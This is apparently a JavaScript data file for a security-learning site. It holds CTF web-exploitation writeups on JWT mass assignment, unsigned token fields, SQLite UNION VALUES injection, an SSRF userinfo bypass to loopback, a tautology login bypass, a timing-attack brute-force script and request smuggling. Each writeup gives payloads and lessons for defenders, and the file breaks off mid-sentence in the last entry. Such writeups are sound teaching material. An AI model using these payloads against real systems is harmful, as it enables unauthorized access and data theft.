'use strict';

/* ========================= 4. DATA ========================= */
const md = String.raw;
const DIFFS = ["Beginner", "Intermediate", "Advanced"];
const TYPES = ["Guide", "Reference", "Cheatsheet", "Writeup", "Template"];
const ORIGINS = ["Original", "Educational example", "Official documentation", "External reference"];

const CATEGORIES = [
  { id: "web", name: "Web Security", blurb: "Protocols, injection, XSS, access control, auth, server-side and API security.", subs: ["Web Fundamentals", "Reconnaissance", "OWASP Top 10", "Injection", "Cross-Site Scripting", "Access Control", "Authentication & Sessions", "Server-Side Vulnerabilities", "API Security", "Advanced Web Topics"] },
  { id: "bounty", name: "Bug Bounty", blurb: "Programs, scope, workflow, validation, impact and professional reporting.", subs: ["Fundamentals", "Scope & Rules", "Recon Workflow", "Testing", "Validation & Impact", "Reporting", "Automation", "Productivity"] },
  { id: "pwn", name: "PWN / Binary Exploitation", blurb: "Architecture, memory, debugging, mitigations and exploitation techniques.", subs: ["Architecture", "Memory & ELF", "Debugging", "Stack Exploitation", "Mitigations", "Format Strings", "Heap", "ROP", "Analysis"] },
  { id: "reverse", name: "Reverse Engineering", blurb: "Executable formats, disassembly, decompilation, debugging and analysis.", subs: ["Fundamentals", "Formats", "Tooling", "Analysis Techniques", "Malware Basics", "Mobile & .NET"] },
  { id: "crypto", name: "Cryptography", blurb: "Math foundations, classical and modern ciphers, hashes and common mistakes.", subs: ["Math Foundations", "Classical", "Encoding & Hashing", "Symmetric", "Asymmetric", "Randomness", "Common Mistakes"] },
  { id: "forensics", name: "Digital Forensics", blurb: "Disk, memory, network and artifact analysis, carving and steganography.", subs: ["Fundamentals", "Disk & File Systems", "Memory", "Network", "Artifacts", "Steganography & Carving", "Tooling"] },
  { id: "osint", name: "OSINT", blurb: "Lawful, privacy-respecting open-source research and verification.", subs: ["Fundamentals", "Search & Social", "Domain & Infrastructure", "Image & Geolocation", "Verification & Privacy"] },
  { id: "misc", name: "Miscellaneous", blurb: "Linux, Windows, networking, scripting, file formats and CTF methodology.", subs: ["Linux", "Windows", "Networking", "Scripting", "File Formats", "Methodology"] }
];

const RESOURCES =[
    {
    "id": "the-napoleon-of-crime",
    "title": "The Napoleon of Crime",
    "cat": "web",
    "sub": "Access Control",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "mass-assignment",
      "privilege-escalation",
      "subdomain-enumeration",
      "jwt",
      "multi-host-auth",
      "hash-based-filename-guessing",
      "ctfd-plugin",
      "ctf"
    ],
    "desc": "A registration handler trusts a client-supplied \"department\" field straight into a signed JWT, granting admin for free; that account is then replayed across several hidden subdomains whose shared API issues different token formats per Host header, eventually unlocking a chatbot-leaked wallet memo, a passphrase-gated host, and a hash-named ledger file that only a CTFd plugin step can finally unseal.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "dianokor",
    "creditUrl": "https://github.com/dianokor/write-up/blob/master/2026/sherlockd_quals/web-exploitation/the-napoleon-of-crime/README.md",
    "objectives": [
      "How mass assignment on a registration endpoint can hand out a privileged role with no exploit beyond \"just ask for it\"",
      "How to discover hidden subdomains behind a generic 404/notFound() page using CSS/bundle artifacts and targeted DNS brute-forcing",
      "How middleware that only guards page routes (and skips /api) can let the same backend API issue a different, more trusted token shape depending on the Host header it's called with",
      "How to reconstruct an undisclosed filename convention from a leaked identifier by trying out its plausible string/byte encodings",
      "Why a flag can require a legitimate CTF-platform plugin interaction (login-gated cookie) rather than being purely a web-app bug"
    ],
    "prereqs": [
      "Understanding of JWT structure, signature verification, and common forgery attempts (alg:none, kid injection, weak-secret brute force) — useful for recognizing when those approaches are the wrong path",
      "Familiarity with mass assignment / over-posting vulnerabilities",
      "Basic DNS/subdomain enumeration technique",
      "Comfort with hashing (SHA-256) and byte/string encoding variants (hex with/without 0x, case, raw bytes)"
    ],
    "related": [
      "sherlockd-crooked-clock-marks",
      "sherlockd-three-desks",
      "sherlockd-silent-witness",
      "sherlockd-game-is-afoot",
      "sherlockd-ledger-of-unsent-invoices"
    ],
    "body": "## Challenge description\n> The Metropolitan Police Service's retired Dossier portal is still answering, and somewhere behind it is the ledger that closes the case. Start at the Dossier: {{https://dossier.gdgrvce.club/}}\n\n## Initial analysis\n\nThe Dossier portal let a user pick their own {{department}} at signup, meaning an admin account was obtainable from a single JSON field with no further exploit needed. Logging in with that account against a hidden SSO host produced a differently-shaped JWT, and a separate hidden ledger explorer accepted *that* token. A transaction hash leaked by the portal's chatbot led to a wallet memo, the memo led to Moriarty's host, and a hash-derived hidden filename (finally unsealed per-team by a CTFd plugin) held the flag.\n\nDossier is a Next.js 16 App Router app; every response carried {{x-middleware-rewrite: /dossier}}. {{POST /api/register}} issued a {{session}} cookie that was a properly-signed HS256 JWT ({{{user:{id,username,department},iat,exp}}}) — the signature itself checked out fine every time. The portal's chatbot, LANTERN ({{POST /api/assistant}}, responding with {{{reply, fumbled}}}), refused to answer guests. An {{?admin=true}} HTML comment, \"backup creds\" text, a fake flag in a JS comment, and a {{robots.txt}} path were all red herrings.\n\nThe real bug was that the registration handler took the client-supplied {{department}} field from the JSON body and wrote it straight into the signed JWT, unvalidated. Both {{forensics}} and {{admin}} were accepted as department values, and a {{forensics}} account was what made LANTERN actually respond.\n\n## Solution\n\n### 1. LANTERN: fuzzing the right keyword out of the chatbot\n\nLANTERN fuzzy-searches across 10 case files. File 0100 stated the final transaction hash was somewhere in the archive, and file 0097 was titled \"The Reichenbach Cipher.\" Sending the chatbot nouns from that story one at a time, only {{Reichenbach}} consistently returned {{fumbled:true}} along with extra content:\n\n~~~\nA: {\"reply\":\"... Take this before I close again:\\n\\n\n   MHhkNGY5ZTFjMmI4YTczMDE2ZmU1MDI5YzM3NDU4OTFhNmJkMGUyZjdjODQ5NjFkM2E1YjIwZTdmOGM5MDQxMjM1\n   ...\",\"fumbled\":true}\n~~~\n\nBase64-decoding that payload gave the transaction hash:\n{{0xd4f9e1c2b8a73016fe5029c3745891a6bd0e2f7c84961d3a5b20e7f8c9041235}}\n\n### 2. Finding the hidden host\n\nChecking roughly twenty public blockchain explorers turned up nothing for that hash, suggesting the \"chain\" was internal to the challenge, not a real one. Hitting an unrelated path returned a 404 whose layout called itself a \"secure services gateway,\" and its JS bundle contained terminal-styled CSS classes Dossier itself never used. Brute-forcing DNS against roughly thirty plausible theme-derived subdomain names (based on that terminal styling) found {{vault.gdgrvce.club}}. Its {{/}} route called {{notFound()}} for anything sent to it, but its CSS still defined {{.vault-search-bar}} and {{.memo-box.memo-real}} — implying a locked page rather than a genuinely missing one. A later discovery of {{auth.gdgrvce.club}} (\"Yard-Auth SSO,\" advertising that \"Session tokens issued here are honoured by connected Yard services\") confirmed that vault's 404 was really an authentication gate, not a dead route.\n\n### 3. Different hosts, different tokens from the same API\n\nOn {{auth}}'s {{/account}} page, selecting {{admin}} as a department was rejected outright (\"not assignable through self-service\") — so the bypass went through the API instead. The site's middleware only guarded page routes and skipped {{/api}} entirely, meaning the *same* backend API ran behind every hostname. {{/api/login}} issued a different token shape depending on which Host header it was called with: logging in at {{auth.gdgrvce.club/api/login}} using the Dossier account that had {{\"department\":\"admin\"}} baked in returned a Yard-Auth token ({{{username, department, isStaff:true, iat}}}), carrying {{department: admin}} straight through. {{vault}} only returned its 200 \"Threadneedle Ledger Explorer\" page for *this* token type when its department was admin — a {{forensics}} account, or a portal-format session token, both got 404 there. Since the cookies were host-only, the relevant cookie had to be copied over by hand between hosts.\n\n### 4. The wallet memo and the spider host\n\nThe leaked transaction's recipient was labeled \"Napoleon Final Disbursement Wallet,\" and the {{memo-box memo-real}} element on vault held: \"Access the web via spider.gdgrvce.club / Pass: <redacted>.\" Visiting the {{spider}} host with the Yard-Auth admin cookie attached and submitting that passphrase at {{/unlock}} set a {{spider_unlocked}} cookie and revealed an HTML comment hidden in the page:\n\n~~~\nTODO(ops): exported files follow ledger_<sha256(txhash)[:16]>.txt\n~~~\n\nThat filename wasn't listed in {{/archive}}, so its exact name had to be computed by trying several plausible encodings of the hash:\n\n~~~python\n# ledgername.py (simplified)\nh = \"0xd4f9e1c2b8a73016fe5029c3745891a6bd0e2f7c84961d3a5b20e7f8c9041235\"\nforms = {\"str_0x_lower\": h.encode(), \"str_no0x\": h[2:].encode(),\n         \"str_0x_upper\": (\"0x\" + h[2:].upper()).encode(), \"raw32bytes\": bytes.fromhex(h[2:])}\nfor k, v in forms.items():\n    print(f\"{k:15s} ledger_{hashlib.sha256(v).hexdigest()[:16]}.txt\")\n~~~\n\nThe form that matched was simply the 66-character lowercase string exactly as the explorer had displayed it, giving {{ledger_7476ad3a4180c44f.txt}}. That file existed, but its contents were only: \"This file is sealed until the Registrar assigns it to your case.\"\n\n### 5. The Registrar\n\nThe sealed page's link pointed at the CTF platform itself: {{/plugins/napoleon/start?next=...}}. This required being logged into CTFd, so opening it once from a logged-in browser session set a {{napoleon_team}} cookie ({{Domain=.gdgrvce.club}}). Sending the Yard-Auth admin cookie, {{spider_unlocked}}, and {{napoleon_team}} together finally opened the file:\n\n~~~\nClosure Seal ................. BASKERVILLE-221B-SEAL-f828\nRegistrar's endorsement: sherlockdgdg{th3_n4p0l30n_0f_cr1m3_BASKERVILLE-221B-SEAL-f828}\n~~~\n\n## Dead ends\n\nA substantial amount of time went into forging the *portal's* JWT directly — trying {{alg:none}}, {{kid}}-based key confusion, and brute-forcing roughly 660 weak HMAC secrets — none of which worked, and none of which turned out to be necessary at all, since {{department}} could simply be set to whatever was wanted at registration in the first place. Sending department-flavored cookies like {{Vault}} or {{Tier 0}} straight to the vault host also only ever produced 404s — vault doesn't accept the portal's token format at all, regardless of its claimed department. Attempts to manipulate {{/account}} with fields like {{approved=1}} or {{department[]=admin}} also always fell back to a {{guest}} role.\n\n## Flag / proof\n\n~~~\nsherlockdgdg{th3_n4p0l30n_0f_cr1m3_BASKERVILLE-221B-SEAL-f828}\n~~~\n\n## Lessons learned\n\n- Mass assignment on registration/profile endpoints is still one of the simplest ways to hand out a privileged role — never let a client dictate any authorization-relevant field (role, department, isAdmin, etc.) directly into a signed token; derive it server-side from a trusted source.\n- A correctly-signed token can still be a privilege escalation vector if its *contents*, not its signature, are attacker-controlled; verifying a signature is necessary but not sufficient.\n- Middleware that protects page routes but excludes {{/api}} leaves the API surface only as safe as the API itself — don't assume route-level middleware is covering everything behind it.\n- The same backend issuing different token shapes/trust levels depending on which hostname it was invoked through is a subtle multi-tenancy/multi-host trust boundary bug; host-based behavior differences deserve explicit testing, not just path-based ones.\n- When a specific resource is referenced by a hash or other derived identifier but its real name isn't given, trying the identifier's plausible string and byte-level encodings (case, prefix, raw bytes vs. hex string) against the same hashing scheme is often enough to reconstruct it without a wordlist.\n- Not every remaining obstacle in a challenge is a vulnerability to find — some, like a CTF-platform plugin requiring a logged-in session, are an intentional \"prove you're really this team\" step and should be engaged with directly rather than attacked.\n\n## References\n\n- OWASP, Mass Assignment / Over-posting vulnerabilities\n- OWASP, JSON Web Token (JWT) security cheat sheet (signature verification, alg confusion, and related pitfalls)"
  },
 {
    "id": "the-ledger-of-unsent-invoices",
    "title": "The Ledger of Unsent Invoices",
    "cat": "web",
    "sub": "Access Control",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "token-signature-bypass",
      "privilege-escalation",
      "sql-injection",
      "union-values",
      "ssrf",
      "url-userinfo-bypass",
      "ctf"
    ],
    "desc": "A session token signs only a subset of its own JSON fields, letting an unsigned clearance value be escalated for free; that unlocks a SQLite injection where UNION SELECT is filtered but UNION VALUES isn't, leaking an internal audit key; an SSRF filter that only checks a URL's hostname is bypassed by hiding the allowed domain in the URL's userinfo while pointing the real host at loopback, reaching an internal audit port to unlock the vault — finishing with a second, separate portal step gated by a team-identity check.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "dianokor",
    "creditUrl": "https://github.com/dianokor/write-up/blob/master/2026/sherlockd_quals/web-exploitation/the-ledger-of-unsent-invoices/README.md",
    "objectives": [
      "How to test whether every field of a signed token is actually covered by its signature, not just the ones that look sensitive",
      "How a SQL injection filter that blocks \"UNION SELECT\" can still be bypassed with \"UNION VALUES\"",
      "How an SSRF allowlist that checks \"does the URL start with this domain\" can be defeated by hiding the allowed domain in userinfo (the user:pass@ part of a URL) while the real host is attacker-controlled",
      "Why a flag can legitimately require crossing from the vulnerable target into an unrelated, intentionally-gated second system"
    ],
    "prereqs": [
      "Familiarity with JWT-style or custom signed tokens and what \"covered by the signature\" actually means",
      "Basic SQL injection and awareness that blocklists on specific keywords (e.g. \"UNION SELECT\") are inherently incomplete",
      "Understanding of URL syntax (scheme://user:pass@host:port/path) and how SSRF allowlist checks are commonly implemented (and misimplemented)"
    ],
    "related": [
      "sherlockd-crooked-clock-marks",
      "sherlockd-three-desks",
      "sherlockd-silent-witness",
      "sherlockd-game-is-afoot"
    ],
    "body": "## Challenge description\n> The Cinderhall Claims Bureau closed its doors years ago, but its portal still answers. One claim was never paid out: an invoice whose margin note is sealed in the night vault.\n>\n> Target: {{https://claims.gdgrvce.club}}\n>\n> [...] Roles, seals, and an audit that only runs at night.\n\n## Initial analysis\n\nSigning up issued a {{warrant}} cookie shaped like {{b64url(sorted JSON).b64url(32-byte signature)}}, with the JSON holding {{badge}}, {{clearance}}, {{exp}}, {{nonce}}, and {{uid}}. A fresh account always started at {{clearance: 1}}, and {{/vault}} responded with {{401 INSPECTOR CLEARANCE REQUIRED}}.\n\nFlipping each field one at a time and re-checking whether the signature still validated showed that the signature only actually covered {{uid}}, {{badge}}, and {{exp}} — **{{clearance}} (and {{nonce}}) were not covered at all**, meaning they could be edited freely without invalidating the signature.\n\n## Solution\n\n### 1. Escalate clearance via the unsigned field\n\nChanging {{clearance}} to {{3}} in the token JSON while leaving the signature untouched was enough: {{/vault}} changed its response to {{403 VAULT LOCKED, night audit incomplete for this bearer}}, and the site's menu grew two new entries, {{/claims/search}} and {{/mirror}}.\n\n### 2. SQL injection with a UNION SELECT filter in place\n\n{{/claims/search?q=}} fed its input straight into a {{LIKE '%q%'}} clause against a SQLite backend — classic SQL injection — but {{UNION SELECT}} was explicitly filtered. SQLite's {{UNION VALUES}} syntax, however, was not:\n\n~~~\nq='                                           -> 400 {\"error\":\"archive index corrupted\"}\nq=x' UNION VALUES((SELECT ...),('t'),('s'))--  -> first column renders the scalar subquery's result\n~~~\n\nEnumerating this way revealed three tables — {{users}}, {{claims}}, and {{config}} — and pulling from {{config}} surfaced {{audit_key}} (redacted), {{audit_path = /internal/night-audit}}, and {{audit_port = 5001}}.\n\n### 3. SSRF via a userinfo-hidden allowlist bypass\n\n{{/mirror}} only fetched URLs that began with {{http://archive.cinderhall.invalid}} — a simple \"does the string start with the allowed domain\" check. Since that's checking the *string*, not the actually-resolved host, putting the allowed domain in the URL's userinfo slot (the {{user:pass@}} segment) while putting the real target host after the {{@}} satisfies the check but still routes the request to the attacker-chosen host — in this case, loopback on the internal audit port:\n\n~~~\nurl=http://archive.cinderhall.invalid@<loopback>:5001/internal/night-audit?key=<redacted>&uid=<my uid>\n-> NIGHT AUDIT ACCEPTED uid=<my uid>\n~~~\n\nWith the night audit \"accepted\" for this account's {{uid}}, {{/vault}} finally opened, revealing {{sherlockd{1nv01ce_0f_C1nd3r5}}} (no {{gdg}} suffix), a key labeled {{WK-<redacted>}}, and a note that \"the ledger's last line is at the Bureau's window\" — pointing to a second, separate site: {{https://bureau.gdgrvce.club}}.\n\n### 4. Second gate: the Bureau window\n\nThat site's form asked for three fields: {{team}}, {{password}}, and {{key}}. After the organizers redeployed it, a comment appeared next to the key field: {{<!-- Flag format: sherlockd{<vault words>_<mark>}gdg -->}}. Submitting the CTFd team name, the team's password, and the vault key (from step 3) returned a dossier containing {{The mark: wright}}.\n\nAppending that mark to the vault phrase from step 3 produces the final flag.\n\n## Dead ends\n\nThe first attempt at the Bureau window used the claims-portal account credentials instead of the actual CTFd team name/password, and the very first request came back {{429 The window is closed to you.}} with roughly a 22-hour cooldown attached. This looked like a rate limit shared across *all* competing teams rather than per-account, so this was flagged to the organizers; after they reset it and clarified that the window wanted the CTFd team identity (not a claims-portal account), the step resolved as described above.\n\n## Flag / proof\n\n~~~\nsherlockd{1nv01ce_0f_C1nd3r5_wright}gdg\n~~~\n\n## Lessons learned\n\n- \"Signed\" only means what's actually inside the signed payload is protected — audit every field in a token's claims individually to confirm the signature covers all of them, rather than assuming a scheme that signs *something* signs *everything*.\n- Keyword-based SQL injection filters (blocking {{UNION SELECT}} specifically) are trivially incomplete; a database's full grammar usually offers equivalent constructs ({{UNION VALUES}} in SQLite) that achieve the same result under a different name.\n- SSRF allowlists that check \"does this string start with an allowed domain\" are bypassable the moment URL userinfo syntax is in play — validate the *parsed, resolved* host, not a prefix of the raw string, and resolve + re-check the IP before connecting (including after any redirect).\n- A chain doesn't have to stay inside one vulnerable application: a flag can legitimately require taking a recovered secret to an entirely separate, intentionally-gated system, and recognizing \"this is a second, different gate\" rather than retrying the same account is itself part of the challenge.\n- When something looks like global infrastructure trouble (a shared rate limit, a confusing 429) rather than a puzzle to solve, it's reasonable to flag it to organizers early instead of spending time treating it as part of the challenge logic.\n\n## References\n\n- OWASP, Testing for Weak Token/Session signature coverage\n- OWASP, SQL Injection (blocklist/keyword-filter bypass patterns)\n- OWASP, Server-Side Request Forgery (URL-parsing and allowlist bypass techniques)"
  },
{
    "id": "the-game-is-a-foot",
    "title": "The Game is A Foot !",
    "cat": "web",
    "sub": "Web Fundamentals",
    "diff": "Beginner",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "cookie-analysis",
      "base64",
      "information-disclosure",
      "robots-txt",
      "sql-injection",
      "auth-bypass",
      "idor",
      "ctf"
    ],
    "desc": "A hastily-built portal leaks a four-part passphrase through four independent, beginner-level web flaws — a base64-encoded cookie, a robots.txt-disclosed hidden file, a classic SQL injection login bypass, and an unauthenticated IDOR on case documents — assembled into the final flag.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "dianokor",
    "creditUrl": "https://github.com/dianokor/write-up/blob/master/2026/sherlockd_quals/web-exploitation/the-game-is-a-foot/README.md",
    "objectives": [
      "How to recognize and decode information quietly leaked in a cookie value",
      "Why robots.txt is a disclosure risk, not an access control, and should be checked early in recon",
      "How to exploit a classic string-concatenation SQL injection to bypass a login form",
      "How to spot and exploit an IDOR where object access has no authorization check"
    ],
    "prereqs": [
      "Basic familiarity with browser dev tools or Burp Suite for inspecting cookies and requests",
      "Basic SQL injection syntax (tautology-based login bypass)",
      "Understanding of what robots.txt is for and why it isn't an access control mechanism"
    ],
    "related": [
      "sherlockd-crooked-clock-marks",
      "sherlockd-three-desks",
      "sherlockd-silent-witness"
    ],
    "body": "## Challenge description\n> The Yard's new Casebook Portal was thrown together in a hurry, and it shows. Four officers each hold a quarter of the passphrase to the evidence vault, and every one of them has been careless with their share.\n>\n> Poke around the site. Recover all four pieces and assemble the vault passphrase.\n\n## Initial analysis\n\nThe challenge is a simple Casebook portal under {{/game/}}. Four officers each \"carelessly\" dropped a piece of a passphrase, which strongly suggested the challenge was really four independent, basic web vulnerabilities stacked together — one flaw per fragment, rather than a single multi-step chain.\n\n## Technical analysis & Solution\n\n### Fragment 1 — careless cookie (base64 disclosure)\n\nSimply visiting {{/game/}} set a {{casebook_ref}} cookie. Decoding its value as base64 revealed the first fragment directly, with no further interaction needed:\n\n~~~\nth3_g4m3\n~~~\n\n### Fragment 2 — robots.txt disclosure\n\n{{robots.txt}} listed {{/game/field-notes/mycroft-memo.txt}} as disallowed — which, as usual, only tells crawlers not to index it, and does nothing to actually restrict access. Fetching the path directly surfaced the second fragment:\n\n~~~\n1s_4f00t\n~~~\n\n### Fragment 3 — SQL injection login bypass\n\nThe {{/game/portal}} login form was vulnerable to a classic tautology-based SQL injection, letting authentication be bypassed without valid credentials:\n\n~~~\nusername=admin' OR '1'='1' --\n~~~\n\nLogging in this way surfaced the third fragment:\n\n~~~\n4t_b4k3r\n~~~\n\n### Fragment 4 — IDOR on case documents\n\nCase documents were served from {{/game/case/<id>}} with no authorization check on which case a given user was allowed to view. Simply requesting the \"sealed\" document at {{/game/case/3}} returned it in full; a margin note in that document contained the fourth fragment:\n\n~~~\nstr33t\n~~~\n\n### Assembling the flag\n\nA few guesses at likely vault-endpoint paths ({{vault}}, {{flag}}, {{unlock}}) all returned 404 — there was no fifth step. The four recovered fragments, concatenated in order, were themselves the vault passphrase and the flag.\n\n## Flag / proof\n\n~~~\nsherlockdgdg{th3_g4m3_1s_4f00t_4t_b4k3r_str33t}\n~~~\n\n## Lessons learned\n\n- Don't assume a cookie's value is opaque just because it isn't human-readable at a glance — always try decoding common encodings (base64 especially) before moving on.\n- {{robots.txt}} is a crawler directive, not an access control; anything listed there that shouldn't be publicly reachable needs a real authorization check, not just an exclusion from search indexing.\n- String-concatenated SQL queries in login forms remain exploitable with the most basic tautology payloads; use parameterized queries/prepared statements, full stop.\n- Object-level access (case documents, user records, etc.) must check that the requesting user is actually authorized to view that specific object — not merely that they're authenticated at all. An ID being guessable or sequential is itself a sign IDOR is worth testing.\n- A challenge framed as \"four careless officers\" is a useful signal in itself: when a description implies several independent small mistakes rather than one deep exploit chain, it's often more efficient to recon broadly first and test each surface for a basic flaw, rather than looking for one sophisticated path through all of them.\n\n## References\n\n- OWASP, Testing for SQL Injection (login bypass patterns)\n- OWASP, Insecure Direct Object References (IDOR)"
  },
{
    "id": "sherlock-d-2026-quals-web-exploitation-the-case-of-the-silent-wi",
    "title": "The Case of the Silent Witness",
    "cat": "web",
    "sub": "Authentication & Sessions",
    "diff": "Intermediate",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "timing-attack",
      "side-channel",
      "token-brute-force",
      "session-fixation-quirk",
      "ctf"
    ],
    "desc": "A token-verification endpoint compares a secret token character by character and sleeps a fixed amount per correct character, leaking the token through response latency; recovering it reveals a second quirk where the verify endpoint never issues a session cookie, requiring a separate session call before the protected evidence endpoint can be read.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "dianokor",
    "creditUrl": "https://github.com/dianokor/write-up/blob/master/2026/sherlockd_quals/web-exploitation/the-case-of-the-silent-witness/README.md",
    "objectives": [
      "How a naive, early-exit string comparison on a server becomes a timing side-channel",
      "How to measure and threshold response latency reliably enough to brute-force a token one character at a time",
      "How to notice that a response's observable side effects (or lack thereof, like a missing cookie) can differ from what its body implies"
    ],
    "prereqs": [
      "Basic familiarity with Python's requests library or similar HTTP client",
      "Understanding of timing attacks and why constant-time comparison matters for secrets",
      "Basic statistics for separating signal from network jitter (taking a minimum/median over repeated samples)"
    ],
    "refs": [
      {
        "t": "OWASP, \"Testing for the Circumvention of Work Flows\" / timing attack guidance",
        "u": "https://owasp.org/www-project-web-security-testing-guide/",
        "k": "External reference"
      },
      {
        "t": "Wikipedia, \"Timing attack\"",
        "u": "https://en.wikipedia.org/wiki/Timing_attack",
        "k": "External reference"
      }
    ],
    "related": [
      "sherlockd-crooked-clock-marks",
      "sherlockd-three-desks"
    ],
    "body": "## Challenge description\n> Sherlock recovered an authentication service belonging to an abandoned investigation system. According to the records, Case #7319 contains classified evidence, but accessing it requires a verification token. [...]\n>\n> There doesn't appear to be any obvious difference between a wrong token and a token that is almost correct. But Sherlock noticed something strange about the service. Not everything about a response is contained in its response body.\n\n## Initial analysis\n\n{{/}} was just a static page; the only endpoint worth anything was {{POST /api/verify}} (JSON {{{\"token\": \"...\"}}}). Missing a token returned 400, and a wrong one returned 403 with {{{\"status\":\"denied\"}}}. The headers, the body, and the lack of any cookie were identical every single time — there was nothing to read out of the response content itself, exactly as the description hinted.\n\nTaking the hint literally and looking outside the response body, the **response time** differed. The baseline round-trip was roughly 133ms, but whenever the first character of the submitted token was correct, the response took roughly 355ms instead — consistent with the server comparing the token one character at a time and sleeping for a fixed interval (~200ms) after each character it matches, before continuing to the next one.\n\n## Technical analysis\n\nThis is the classic non-constant-time comparison timing side-channel: instead of comparing the full candidate against the full secret in constant time and returning a single pass/fail, the server appears to walk the token character by character, adding a fixed delay for every character that matches so far. That turns \"is this token correct\" into \"how many characters at the front of this token are correct,\" which can be recovered one position at a time by racing every candidate character against the clock.\n\nThe second, separate behavior worth noting: a *successful* {{/api/verify}} call (200, {{{\"status\":\"authenticated\"}}}) still did not set a session cookie. The actual session — and therefore actual access to the protected evidence — came from calling a different endpoint, {{/api/session}}, with the same recovered token. This is a reminder that recovering a secret and being \"authenticated\" aren't automatically the same as being granted a session; the service's real authorization boundary lived one endpoint further than where the token was checked.\n\n## Solution\n\n### 1. Establish a timing baseline and threshold\n\nFor each position, the round-trip time for {{prefix + \"\\x01\"}} (a character known to be wrong, since {{\\x01}} can't be part of a legitimate token) was sampled three times and the median taken as the baseline for that position. Any candidate character whose response came back more than ~120ms slower than that baseline was treated as a hit — and to rule out jitter, a hit was only accepted after re-confirming it with two more requests, keeping it only if both retries also cleared the threshold:\n\n~~~python\nbase = sorted(req(prefix + \"\\x01\")[0] for _ in range(3))[1]\nwhile True:\n    for c in CS:\n        d, r = req(prefix + c)\n        if d > base + 0.12:\n            d2, _ = req(prefix + c); d3, _ = req(prefix + c)\n            if min(d2, d3) > base + 0.12:\n                found = c; nb = min(d, d2, d3); break\n    prefix += found\n    base = nb          # simplified — retry/backoff, logging, and the stop condition are omitted\n~~~\n\nRequests were sent sequentially with a 0.1s pause between them to keep load on the server low and timing measurements clean, rather than trying to parallelize the brute force.\n\n### 2. Recover the token and escalate to a session\n\nRepeating the per-position scan recovered a 6-character token (redacted here). Submitting it to {{/api/verify}} returned 200 with {{{\"status\":\"authenticated\"}}} — but, as noted above, no cookie came with it.\n\nCalling {{POST /api/session}} with that same recovered token is what actually attached a session cookie. Only with that cookie did {{GET /api/evidence}} return the protected content:\n\n~~~json\n{\"case\":\"7319\",\"evidence\":\"The witness was moved at 23:41.\",\"flag\":\"sherlockdgdg{...}\"}\n~~~\n\n## Flag / proof\n\n~~~\nsherlockdgdg{s1l3nce_sp34ks_1n_m1ll1s3c0nds}\n~~~\n\n## Lessons learned\n\n- Secret comparisons (tokens, API keys, HMACs, password hashes) must be done in constant time regardless of how many leading bytes match; an early-exit, per-character comparison — especially one with an added delay per match — turns \"correct or not\" into \"how many characters are correct,\" which is brute-forceable one position at a time.\n- A response's body isn't the whole response: timing, headers, and side effects (cookies set or not set) can all leak information or define the real authorization boundary, and testing should account for all of them, not just status code and body content.\n- Passing a credential check (200 / \"authenticated\") is not the same guarantee as being granted a session; look for where state (cookies, tokens, server-side session records) actually gets created, since that may be a separate endpoint from the one that validates the secret.\n- When measuring timing side-channels, always separate signal from jitter with repeated sampling (median/minimum over several requests, re-confirmation of a suspected hit) rather than trusting a single measurement.\n\n## References\n\n- OWASP guidance on timing-based side-channel testing\n- Background on timing attacks and constant-time comparison as a mitigation"
 },
 {
    "id": "the-adventure-of-the-three-desks",
    "title": "The Adventure of the Three Desks",
    "cat": "web",
    "sub": "Advanced Web Topics",
    "diff": "Advanced",
    "type": "Writeup",
    "origin": "Original",
    "date": "2026-12-20",
    "tags": [
      "http-request-smuggling",
      "cl.cl-desync",
      "response-queue-poisoning",
      "duplicate-content-length",
      "ctf"
    ],
    "desc": "Conflicting duplicate Content-Length headers let a \"front desk\" and an \"archive\" disagree on where a request ends, smuggling hidden backroom requests whose responses surface on later requests over the same connection — chained into forging a finalize receipt for a flag.",
    "event": "Sherlock'd CTF 2026 Qualifiers",
    "credit": "dianokor",
    "creditUrl": "https://github.com/dianokor/write-up/blob/master/2026/sherlockd_quals/web-exploitation/the-adventure-of-the-three-desks/README.md",
    "objectives": [
      "How a chain of proxies/services that each parse framing (Content-Length vs Transfer-Encoding) differently opens up request smuggling",
      "How to detect a CL.CL desync by measuring body-byte counts via an echo endpoint",
      "How to queue smuggled requests on one connection and read their responses off later, unrelated requests"
    ],
    "prereqs": [
      "Basic familiarity with Burp Suite or raw socket/HTTP tooling",
      "Understanding of HTTP/1.1 request framing (Content-Length, Transfer-Encoding, chunked)",
      "Familiarity with classic request smuggling concepts (front-end/back-end disagreement)"
    ],
    "refs": [
      {
        "t": "PortSwigger, \"HTTP request smuggling\"",
        "u": "https://portswigger.net/web-security/request-smuggling",
        "k": "External reference"
      },
      {
        "t": "HTTP/1.1 message framing (RFC 9112, obsoletes RFC 7230)",
        "u": "https://www.rfc-editor.org/rfc/rfc9112",
        "k": "External reference"
      }
    ],
    "related": [
      "sherlockd-crooked-clock-marks",
      "request-smuggling-cl-te-family"
    ],
    "body": "## Challenge description\n> Every statement passes three desks: the front desk, the transit clerk, and the archive. Each one counts the pages its own way. The front desk turns away anyone asking for the backroom, but it only reads the top sheet.\n\nOnly a single web service is given — no files.\n\n## Initial analysis\n\n{{GET /api/catalog}} was effectively the manual. The public API exposed {{POST /api/intake}} and {{GET /api/echo}}, among others. The backroom exposed {{GET /backroom/records/open}} (a one-time ticket for the latest receipt) and {{GET /backroom/records/finalize}} (taking {{X-Case-Token}} and {{X-Receipt: <number>:<full SHA-256 hex>}}). Both backroom endpoints required {{X-Desk-Origin: front}}. The catalog also disclosed the desk order (front → transit → archive), the framing fields in play ({{Content-Length}}, {{Transfer-Encoding}}), and a pointed hint: \"A response surfaced by a later request may belong to an earlier operation.\"\n\nCalling the backroom directly returns 403. The {{intake}} receipt only shows the first 16 hex characters of a SHA-256 — but since the request body is already known, the full hash can simply be computed locally rather than extracted from the response.\n\n## Dead ends\n\nThe first avenue explored was the classic CL.TE / TE.CL family: several combinations mixing in {{Transfer-Encoding: chunked}} alongside {{Content-Length}} caused the connection to hang with no response at all, and even blocked subsequent requests on the same connection from completing. This suggested the front desk honors only {{Content-Length}} while the transit clerk honors {{chunked}} — but a simpler desync 